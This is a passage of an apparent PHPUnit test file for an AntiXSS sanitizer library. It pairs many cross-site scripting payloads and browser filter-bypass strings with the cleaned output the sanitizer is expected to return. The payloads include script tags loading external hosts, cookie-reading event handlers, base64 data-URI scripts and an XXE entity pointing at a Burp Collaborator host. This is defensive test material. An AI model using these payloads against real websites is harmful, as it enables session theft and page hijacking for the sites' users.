        static::assertTrue($antiXss->isXssFound());

        $initial = $antiXss->xss_clean('script src=//example.com/x.js>');
        static::assertSame('script src=//example.com/x.js>', $initial);
        static::assertSame('Anna &lt;script src=//example.com/x.js>', $firstName . $initial);

        // ... also alone, behind a tag and if it's only left at the end by the cleaning
        foreach (
            [
                '<'                             => '&lt;',
                '<b>Anna</b><'                  => '<b>Anna</b>&lt;',
                'Anna <onload'                  => 'Anna &lt;',
                'a<<script>x</script>'          => 'a&lt;',
                "<script>x</script>Anna <\x00" => 'Anna &lt;',
            ] as $input => $expected
        ) {
            static::assertSame($expected, $antiXss->xss_clean($input), 'testing: ' . $input);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $input);
        }

        // ... and in every string of an array
        static::assertSame(
            ['Anna &lt;', 'script src=//example.com/x.js>'],
            $antiXss->xss_clean(['Anna <', 'script src=//example.com/x.js>'])
        );
        static::assertTrue($antiXss->isXssFound());

        // no tag: the "<" is not the last char or it's already encoded
        foreach (['1 < 2', 'Anna < ', "Anna <\n", 'Anna &lt;', 'Anna %3C', '< 1 year'] as $input) {
            static::assertSame($input, $antiXss->xss_clean($input), 'testing: ' . $input);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $input);
        }
    }

    public function testXssClean()
    {
        $harm_string = "Hello, i try to <script>alert('Hack');</script> your site";

        $harmless_string = (new AntiXSS())->xss_clean($harm_string);

        static::assertSame('Hello, i try to  your site', $harmless_string);

        // \v (vertical whitespace) isn't working on travis-ci ?

        $testArray = [
            '<div BACKGROUND="mocha:alert(\'XSS\')">
        <!-- image:xss -->
        <IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>
        <IMG SRC="jav&#x09;ascript:alert(\'XSS\');">
        <img/src=`%00`" . \n . "onerror=this.onerror=confirm(1)>
        <img/src=`%00` onerror=this.onerror=confirm(1)
        <!-- file:xss -->
        <script SRC="http://absynth.de/x.js"></script>
        <layer SRC="http://absynth.de/x.js"></layer>
        <!-- style:xss -->
        <LINK REL="stylesheet" HREF="javascript:alert(\'XSS\');">
        <DIV STYLE="background-image: url(javascript:alert(\'XSS\')">
          <div style=background-image:expression(alert(\'XSS\'));">lall</div>
        </div>
      </div>' => '<div BACKGROUND="(\'XSS\')">
        &lt;!-- image:xss --&gt;
        <IMG >&lt;/layer&gt;
        &lt;!-- style:xss --&gt;
        &lt;LINK REL="stylesheet" HREF=""&gt;
        <DIV >
          <div >lall</div>
        </div>
      </div>',
            '<img/src=">" onerror=alert(1)>
      <button/a=">" autofocus onfocus=alert&#40;1&#40;></button>
      <button a=">" autofocus onfocus=alert&#40;1&#40;>' => '<img/src=">">
      &lt;button/a="&gt;" autofocus >&lt;/button&gt;
      &lt;button a="&gt;" autofocus >', // autofocus trick | https://html5sec.org/#7
            'http://vulnerable.info/poc/poc.php?foo=%3Csvg%3E%3Cscript%3E/%3C1/%3Ealert(document.domain)%3C/script%3E%3C/svg%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => 'http://vulnerable.info/poc/poc.php?foo=&lt;svg&gt;&lt;/svg&gt;',
            '"><svg><script>/<@/>alert(1337)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '">&lt;svg&gt;alert&#40;1337&#41;', // Bypassing Chrome’s Anti-XSS Filter | 2015: http://vulnerable.info/bypassing-chromes-anti-xss-filter/
            'Location: https://www.google.com%3a443%2fcse%2ftools%2fcreate_onthefly%3b%3c%2ftextarea%3e%3csvg%2fonload%3dalert%28document%2edomain%29%3e%3b%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => 'Location: https://www.google.com:443/cse/tools/create_onthefly;&lt;/textarea&gt;&lt;svg/&gt;;/../../../../../../../../../../../../../../', // Google XSS in IE | 2015: http://blog.bentkowski.info/2015/04/xss-via-host-header-cse.html
            'Location: http://example.jp:xyz%27onclick%3D%27a%5Cu006c%5Cu0065%5Cu0072t(1)%27/2.php'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => 'Location: http://example.jp:xyz\'=\'alert&#40;1&#41;\'/2.php',
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><feImage> <set attributeName="xlink:href" to="data:image/svg+xml;charset=utf-8;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4NCg=="/></feImage> </svg>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         => '&lt;svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"&gt;<feImage> <set attributeName="xlink:href" to="PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4NCg=="/></feImage> &lt;/svg&gt;', // SVG-XSS | https://html5sec.org/#95
            '<a target="_blank" href="data:text/html;BASE64youdummy,PHNjcmlwdD5hbGVydCh3aW5kb3cub3BlbmVyLmRvY3VtZW50LmRvY3VtZW50RWxlbWVudC5pbm5lckhUTUwpPC9zY3JpcHQ+">clickme in firefox</a><a/\'\'\' target="_blank" href=data:text/html;;base64,PHNjcmlwdD5hbGVydChvcGVuZXIuZG9jdW1lbnQuYm9keS5pbm5lckhUTUwpPC9zY3JpcHQ+>firefox11</a>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '<a target="_blank" href="">clickme in firefox</a><a/ target="_blank">firefox11</a>', // data: URI with base64 encoding bypass exploiting Firefox | 2012: https://bugzilla.mozilla.org/show_bug.cgi?id=255107
            'http://securitee.tk/files/chrome_xss.php?a=<script>void(\'&b=\');alert(1);</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => 'http://securitee.tk/files/chrome_xss.php?a=', // Bypassing Chrome’s Anti-XSS filter | 2012: http://blog.securitee.org/?p=37
            'with(document)body.appendChild(createElement(\'iframe onload=&#97&#108&#101&#114&#116(1)>\')),body.innerHTML+=\'\''                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => 'with(document)body(createElement(\'iframe =alert&#40;1&#41;>\')),body+=\'\'', // IE11 in IE8 docmode #mxss | https://twitter.com/0x6D6172696F/status/626379000181596160
            'http://www.nowvideo.sx/share.php?id=foobar&title=\'\';with(document)body.appendChild(createElement(\\\'iframe onload =&#97&#108&#101&#114&#116(1)>\\\')),body.innerHTML+=\\\'\\\'//\\\';with(document)body.appendChild(createElement(\\\'iframe onload=&#97&#108&#101&#114&#116(1)>\\\')),body.innerHTML+=\\\'\\\'//";with(document)body.appendChild(createElement(\\\'iframe onload=&#97&#108&#101&#114&#116(1)>\\\')),body.innerHTML+=\\\'\\\'//\";with(document)body.appendChild(createElement(\\\'iframe onload=&#97&#108&#101&#114&#116(1)>\\\')),body.innerHTML+=\\\'\\\'//--></SCRIPT>">\'><SCRIPT>with(document)body.appendChild(createElement(\\\'iframe onload=&#97&#108&#101&#114&#116(1)>\\\')),body.innerHTML+=\\\'\\\'</SCRIPT>=&{}'                                                                                                                         => "http://www.nowvideo.sx/share.php?id=foobar&title='';with(document)body(createElement(\'iframe  =alert&#40;1&#41;>\')),body+=\'\'//\';with(document)body(createElement(\'iframe =alert&#40;1&#41;>\')),body+=\'\'//\";with(document)body(createElement(\'iframe =alert&#40;1&#41;>\')),body+=\'\'//\\\";with(document)body(createElement(\'iframe =alert&#40;1&#41;>\')),body+=\'\'//-->\">'>\')),body+=\'\'=&{}",
            '<div><embed allowscriptaccess=always src=/xss.swf><base href=//l0.cm/</div>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '<div>&lt;embed allowscriptaccess=always src=/xss.swf&gt;&lt;base href=//l0.cm/</div>', // 2016 | http://mksben.l0.cm/2016/05/xssauditor-bypass-flash-basetag.html
            '<base href="javascript:/a/+alert(1)//">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => '&lt;base href=""&gt;',
            '<base href=data:/,alert(1)/>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '&lt;base href=data:/,alert&#40;1&#41;/&gt;',
            '<base href=javascript:/0/><iframe src=,alert(1)></iframe>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '&lt;base href=/0/&gt;&lt;iframe src=,alert&#40;1&#41;&gt;&lt;/iframe&gt;',
            '<!DOCTYPE foo [&lt;!ENTITY xxe46471 SYSTEM "http://4mr71zbvk10c5vd1k074izfvbmhnxdi7xw.burpcollaborator.net"> ]>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '&lt;!DOCTYPE foo [&lt;!ENTITY xxe46471 SYSTEM "http://4mr71zbvk10c5vd1k074izfvbmhnxdi7xw.burpcollaborator.net"> ]>', // XXE injection | 2015: http://blog.portswigger.net/2015/05/burp-suite-now-reports-blind-xxe.html
            "<iframe name=alert(1) src=\"//somedomain?x=',__defineSetter__('x',eval),x=name,'\"></iframe>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '&lt;iframe name=alert&#40;1&#41; src="//somedomain?x=\',__defineSetter__(\'x\',eval),x=name,\'"&gt;&lt;/iframe&gt;',
            "<script>x = '',__defineSetter__('x',alert),x=1,'';</script>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '', // NoScript XSS filter bypass | 2015: http://blog.portswigger.net/2015/07/noscript-xss-filter-bypass.html
            '"><a href="JAVASCRIPT:%E2%80%A8alert`1`">CLICKME 😃'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '"><a href="">CLICKME 😃', // NoScript XSS filter bypass | 2015: https://twitter.com/0x6D6172696F/status/623081477002014720?s=02
            '<div id="b" style="font-family:a/**/ression(alert(1))(\'\\\')exp\\\')">aa</div>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '<div id="b" >aa</div>', // IE | 2014: http://wooyun.org/bugs/wooyun-2014-068564
            '<a href="jar:http://SEVER/flash3.bin!/flash3.swf">xss</a>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '<a href="">xss</a>', // Firefox | 2007: https://bugzilla.mozilla.org/show_bug.cgi?id=369814
            '<li><a href="?bypass=%3Clink%20rel=%22import%22%20href=%22?bypass=%3Cscript%3Ealert(document.domain)%3C/script%3E%22%3E">Now click to execute arbitrary JS</a></li>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '<li><a href="">Now click to execute arbitrary JS</a></li>', // Chrome 33 | 2015: view-source:https://html5sec.org/test/bypass
            '<scr<script>ipt>alert(1)</sc<script>ri<script>pt>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         => '<scralert(1)&lt;/scpt>', // 2015: https://frederic-hemberger.de/talks/froscon-xss/#/17
            '<svg </onload ="1> (_=alert,_(1337)) "">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '&lt;svg &lt;/"&gt;',
            '<svg><script>/<@/>alert(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '&lt;svg&gt;alert&#40;1&#41;',
            '<svg/onload=alert`xss`>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => '&lt;svg/&gt;', // FF34+, Edge | 2015 | https://www.davidsopas.com/win-50-amazon-gift-card-with-a-xss-challenge/
            '<script/src=//⑭.₨>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '', // Edge | 2016 | https://twitter.com/0x6D6172696F/status/784356959063535616
            '<p/onclick=alert(/xss/)>a'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '<p/>a',
            '<iframe/src=//14.rs>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '&lt;iframe/src=//14.rs&gt;',
            '<iframe src="https:http://example.com ">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '&lt;iframe src="https:http://example.com "&gt;',
            '<p/oncut=alert`xss`>x'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '<p/>x',
            '<svg/onload=alert(/XSS/)>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '&lt;svg/&gt;', // FF40 | 2015 | https://www.davidsopas.com/win-50-amazon-gift-card-with-a-xss-challenge/
            '<http://onclick%3d1/alert%601%60//'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;http://', // 2015 | https://twitter.com/brutelogic/status/673098162635202560
            '<a href="data:　, &lt &NewLine; script &gt alert(1) &lt /script &gt ">CLICK'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '<a href="">CLICK', // FF45 | 2016 | https://twitter.com/0x6D6172696F/status/716364272889176064
            'http://www.wolframalpha.com/input/?i=1&n=%22%3E%3Cscript%20src=//3237054390/1%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => 'http://www.wolframalpha.com/input/?i=1&n=">', // 2015 | https://twitter.com/brutelogic/status/671740844450426880
            '<svg onload=1?alert(9):0>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '&lt;svg &gt;', // 2015 | https://twitter.com/brutelogic/status/669852435209416704
            '<style>@KeyFrames x{</style><div style=animation-name:x onanimationstart=alert(1)> <'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '&lt;style&gt;@KeyFrames x{&lt;/style&gt;<div  > &lt;', // Chrome | 2016 | https://twitter.com/0x6D6172696F/status/669183179165720576
            '<style>:target{zoom:2;transition:1s}</style><div id=x ontransitionend=alert(1)>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '&lt;style&gt;:target{zoom:2;transition:1s}&lt;/style&gt;<div id=x >', // https://twitter.com/cgvwzq/status/684316889221337088
            '<brute contenteditable onblur=alert(1)>lose focus!<brute onclick=alert(1)>click this!<brute oncopy=alert(1)>copy this!<brute oncontextmenu=alert(1)>right click this!<brute oncut=alert(1)>copy this!<brute ondblclick=alert(1)>double click this!<brute ondrag=alert(1)>drag this!<brute contenteditable onfocus=alert(1)>focus this!<brute contenteditable oninput=alert(1)>input here!<brute contenteditable onkeydown=alert(1)>press any key!<brute contenteditable onkeypress=alert(1)>press any key!<brute contenteditable onkeyup=alert(1)>press any key!<brute onmousedown=alert(1)>click this!<brute onmousemove=alert(1)>hover this!<brute onmouseout=alert(1)>hover this!<brute onmouseover=alert(1)>hover this!<brute onmouseup=alert(1)>click this!<brute contenteditable onpaste=alert(1)>paste here!<brute style=font-size:500px onmouseover=alert(1)>0000' => '<brute contenteditable >lose focus!<brute >click this!<brute >copy this!<brute >right click this!<brute >copy this!<brute >double click this!<brute >drag this!<brute contenteditable >focus this!<brute contenteditable >input here!<brute contenteditable >press any key!<brute contenteditable >press any key!<brute contenteditable >press any key!<brute >click this!<brute >hover this!<brute >hover this!<brute >hover this!<brute >click this!<brute contenteditable >paste here!<brute  >0000', // 2015 | http://brutelogic.com.br/blog/agnostic-event-handlers/
            '<x contextmenu=">"><acronym%0Cx=""%09oncut+=%09d=document;a=d.createElement("a");a.href="img/hacked1.jpg";a.download="open.me";d.body.appendChild(a);a.click()+><option><input type=submit>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '<x contextmenu=">"><acronym x=""%09+=%09d=document;a=d.createElement("a");a.href="img/hacked1.jpg";a.download="open.me";d.body(a);a.click()+><option>&lt;input type=submit&gt;', // http://brutelogic.com.br/webgun/
            '<h1/onclick=alert(1)>a'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => '<h1/>a',
            '")}alert(/XSS/);{//'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '")}alert&#40;/XSS/&#41;;{//',
            '<svg onload=alert(1)>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '&lt;svg &gt;', // 2015: https://twitter.com/ret2libc/status/635923671681507328
            "<style onload='execScript(/**/\"\x61lert&#40 1&#41\",\"j\x61vascript\");'>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '&lt;style &gt;', // IE | 2015: https://twitter.com/soaj1664ashar/status/635040931289370624
            '<​script>alert `1`</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '',
            '<form id="test"></form><button form="test" formaction="javascript:alert(1)">X</button>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => '&lt;form id="test"&gt;&lt;/form&gt;&lt;button  &gt;X&lt;/button&gt;',
            '<input onfocus=write(1) autofocus>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;input  autofocus&gt;',
            '<input onblur=write(1) autofocus><input autofocus>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;input  autofocus&gt;&lt;input autofocus&gt;',
            '<video poster=javascript:alert(1)//></video>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '&lt;video /&gt;&lt;/video&gt;',
            '<Video> <source onerror = "javascript: alert (XSS)">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '&lt;Video&gt; &lt;source &gt;',
            '<body onscroll=alert(1)><br><br><br><br><br><br>...<br><br><br><br><input autofocus>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '&lt;body &gt;<br><br><br><br><br><br>...<br><br><br><br>&lt;input autofocus&gt;',
            '<form id=test onforminput=alert(1)><input></form><button form=test onformchange=alert(2)>X</button>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '&lt;form id=test &gt;&lt;input&gt;&lt;/form&gt;&lt;button  &gt;X&lt;/button&gt;',
            '<video><source onerror="alert(1)">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;video&gt;&lt;source &gt;',
            '<video onerror="alert(1)"><source></source></video>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '&lt;video &gt;&lt;source&gt;&lt;/source&gt;&lt;/video&gt;',
            '<form><button formaction="javascript:alert(1)">X</button>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '&lt;form&gt;&lt;button &gt;X&lt;/button&gt;',
            '<body oninput=alert(1)><input autofocus>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '&lt;body &gt;&lt;input autofocus&gt;',
            '<math href="javascript:alert(1)">CLICKME</math>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '&lt;math href=""&gt;CLICKME&lt;/math&gt;',
            '<math> <!-- up to FF 13 --> <maction actiontype="statusline#http://google.com" xlink:href="javascript:alert(2)">CLICKME</maction>  <!-- FF 14+ --> <maction actiontype="statusline" xlink:href="javascript:alert(3)">CLICKME<mtext>http://http://google.com</mtext></maction> </math>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '&lt;math&gt; &lt;!-- up to FF 13 --&gt; <maction actiontype="statusline#http://google.com" >CLICKME</maction>  &lt;!-- FF 14+ --&gt; <maction actiontype="statusline" >CLICKME<mtext>http://http://google.com</mtext></maction> &lt;/math&gt;',
            '<​img[a][b]src=x[d]onerror[c]=[e]"alert(1)">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '< img[a][b]src=x[d][c]=[e]"alert&#40;1&#41;">',
            '<a href="[a]java[b]script[c]:alert(1)">XXX</a>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => '<a href="">XXX</a>',
            '<form action="" method="post"> <input name="username" value="admin" /> <input name="password" type="password" value="secret" /> <input name="injected" value="injected" dirname="password" /> <input type="submit"> </form>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '&lt;form action="" method="post"&gt; &lt;input name="username" value="admin" /&gt; &lt;input name="password" type="password" value="secret" /&gt; &lt;input name="injected" value="injected" dirname="password" /&gt; &lt;input type="submit"&gt; &lt;/form&gt;',
            '<link rel="import" href="test.svg" />'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '&lt;link rel="import" href="test.svg" /&gt;',
            '<iframe srcdoc="&lt;img src&equals;x:x onerror&equals;alert&lpar;1&rpar;&gt;" />'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => '&lt;iframe  /&gt;',
            '<picture><source srcset="x"><img onerror="alert(1)"></picture>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => '<picture>&lt;source srcset="x"&gt;<img ></picture>',
            '<picture><img srcset="x" onerror="alert(1)"></picture>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => '<picture><img srcset="x" ></picture>',
            '<img srcset=",,,,,x" onerror="alert(1)">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '<img srcset=",,,,,x" >',
            '<table background="javascript:alert(1)"></table>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => '<table background="(1)"></table>',
            '<comment><img src="</comment><img src=x onerror=alert(1)//">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '<comment><img src="">',
            '<![><img src="]><img src=x onerror=alert(1)//">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '<![><img src="">', // up to Opera 11.52, FF 3.6.28
            '<svg><![CDATA[><image xlink:href="]]><img src=xx:x onerror=alert(2)//"></svg>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             => '&lt;svg&gt;&lt;![CDATA[><image >&lt;/svg&gt;', // IE9+, FF4+, Opera 11.60+, Safari 4.0.4+, GC7+
            '<img src onerror /" \'"= alt=alert(1)//">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '<img >',
            '?x=<img+src=x+onerror=`ö`-alert(1)>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '?x=<img+src=x+>', // Chrome 2016/07
            '<audio src=data:;base64,//MUxHNtYWxsZXN0LW1wMy1ieS1AcWFi//MUxCc+Ij4vPlw+PHN2Zy9vbmxvYWQ9//MUxGFsZXJ0KCdAcWFiJyk7cWFiYW5k//MUxA oncanplay=XSS'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '&lt;audio ',
            '<meta http-equiv=x-ua-compatible content=ie=8>1<comment onresize=alert(1) contenteditable>1'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '&lt;meta http-equiv=x-ua-compatible content=ie=8&gt;1<comment  contenteditable>1', // IE11
            '<?xml version="1.0" encoding="utf-8" ?><x:script
xmlns:x="http://www.w3.org/1999/xhtml ">alert(1&#00000041;' => '&lt;?xml version="1.0" encoding="utf-8" ?&gt;alert&#40;1&#41;', // IE11
            '<%/%=%&#62<&#112/&#111&#110&#114&#101&#115&#105&#122&#101=&#97&#108&#101&#114&#116(1)//>'                                                                                                                                  => '&lt;%/%=%&gt;&lt;p/&gt;',
            '<style><img src="</style><img src=x onerror=alert(1)//">'                                                                                                                                                                  => '&lt;style&gt;<img src="">',
            '<head><base href="javascript://"/></head><body><a href="/. /,alert(1)//#">XXX</a></body>'                                                                                                                                  => '&lt;head&gt;&lt;base href=""/&gt;&lt;/head&gt;&lt;body&gt;<a href="">XXX</a>&lt;/body&gt;',
            '<SCRIPT FOR=document EVENT=onreadystatechange>alert(1)</SCRIPT>'                                                                                                                                                           => 'alert&#40;1&#41;',
            '<OBJECT CLASSID="clsid:333C7BC4-460F-11D0-BC04-0080C7055A83"><PARAM NAME="DataURL" VALUE="javascript:alert(1)"></OBJECT>'                                                                                                  => '&lt;OBJECT CLASSID="clsid:333C7BC4-460F-11D0-BC04-0080C7055A83"&gt;<PARAM NAME="DataURL" VALUE="(1)">&lt;/OBJECT&gt;',
            '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>'                                                                                                                                       => '&lt;object data="PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="&gt;&lt;/object&gt;',
            '<embed src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></embed>'                                                                                                                                          => '&lt;embed src=""&gt;&lt;/embed&gt;',
            '<b <script>alert(1)//</script>0</script></b>'                                                                                                                                                                              => '<b 0&lt;/b>',
            '<// style=x:expression\28write(1)\29>'                                                                                                                                                                                     => '&lt;// &gt;', // IE7
            '<style>*{x:ｅｘｐｒｅｓｓｉｏｎ(write(1))}</style>'                                                                                                                                                                                  => '&lt;style&gt;*{x:ｅｘｐｒｅｓｓｉｏｎ(write(1))}&lt;/style&gt;', // IE6
            '<div style="background:url(test5.svg)">PRESS ENTER</div>'                                                                                                                                                                  => '<div >PRESS ENTER</div>', // Up to Opera 12.x
            '<?xml-stylesheet type="text/css"?><root style="x:expression(write(1))"/>'                                                                                                                                                  => '&lt;?xml-stylesheet type="text/css"?&gt;<root />', // IE7
            '<?xml-stylesheet type="text/css" href="data:,*%7bx:expression(write(2));%7d"?>'                                                                                                                                            => '&lt;?xml-stylesheet type="text/css" href="data:,*{x:write(2));}"?&gt;', // IE8 -> IE10
            '<x xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load" ev:handler="javascript:alert(1)//#x"/>'                                                                                                                    => '<x xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load" ev:handler="(1)//#x"/>',
            '<iframe sandbox="allow-same-origin allow-forms allow-scripts" src="http://example.org/"></iframe>'                                                                                                                         => '&lt;iframe sandbox="allow-same-origin allow-forms allow-scripts" src="http://example.org/"&gt;&lt;/iframe&gt;',
            '<!-- `<img/src=xx:xx onerror=alert(1)//--!>'                                                                                                                                                                               => '&lt;!-- `<img/>',
            '<title onpropertychange=alert(1)></title><title title=></title>'                                                                                                                                                           => '&lt;title &gt;&lt;/title&gt;&lt;title title=&gt;&lt;/title&gt;',
            '<​iframe src="data:text/html,&lt;iframe src=\'data:text/html,%26lt;iframe onload=alert(1)&gt;\'&gt;"></iframe>'                                                                                                            => '&lt; iframe src="data:text/html,&lt;iframe src=\'data:text/html,&lt;iframe &gt;\'>">&lt;/iframe&gt;',
            '<!--<img src="--><​img src=x onerror=alert(1)//">'                                                                                                                                                                         => '&lt;!--<img src="">',
            '<​frameset onload=alert(1)>'                                                                                                                                                                                               => '&lt; frameset &gt;',
            '<​body oninput=alert(1)><​input autofocus>'                                                                                                                                                                                => '&lt; body &gt;&lt; input autofocus&gt;',
            '<​video poster=javascript:alert(1)//></video>'                                                                                                                                                                             => '&lt; video poster=(1)//&gt;&lt;/video&gt;',
            '<a style="-o-link:\'javascript:alert(1)\';-o-link-source:current">X</a>'                                                                                                                                                   => '<a >X</a>',
            '<a href="applescript://com.apple.scripteditor?action=new&script=display%20dialog%20%22Hello%2C%20World%21%22">applescript</a>'                                                                                             => '<a href="">applescript</a>',
            '<a onmouseoveronmouseover="alert(document.cookie)"onmouseover="alert(document.cookie)">xxs</a>'                                                                                                                            => '<a >xxs</a>',
            '<a onmouseover="alert(document.cookie)">xxs</a>'                                                                                                                                                                           => '<a >xxs</a>',
            '<a onmouseover=alert(document.cookie)>xxs</a>'                                                                                                                                                                             => '<a >xxs</a>',
            '<a onerror="alert(document.cookie)">xxs</a>'                                                                                                                                                                               => '<a >xxs</a>',
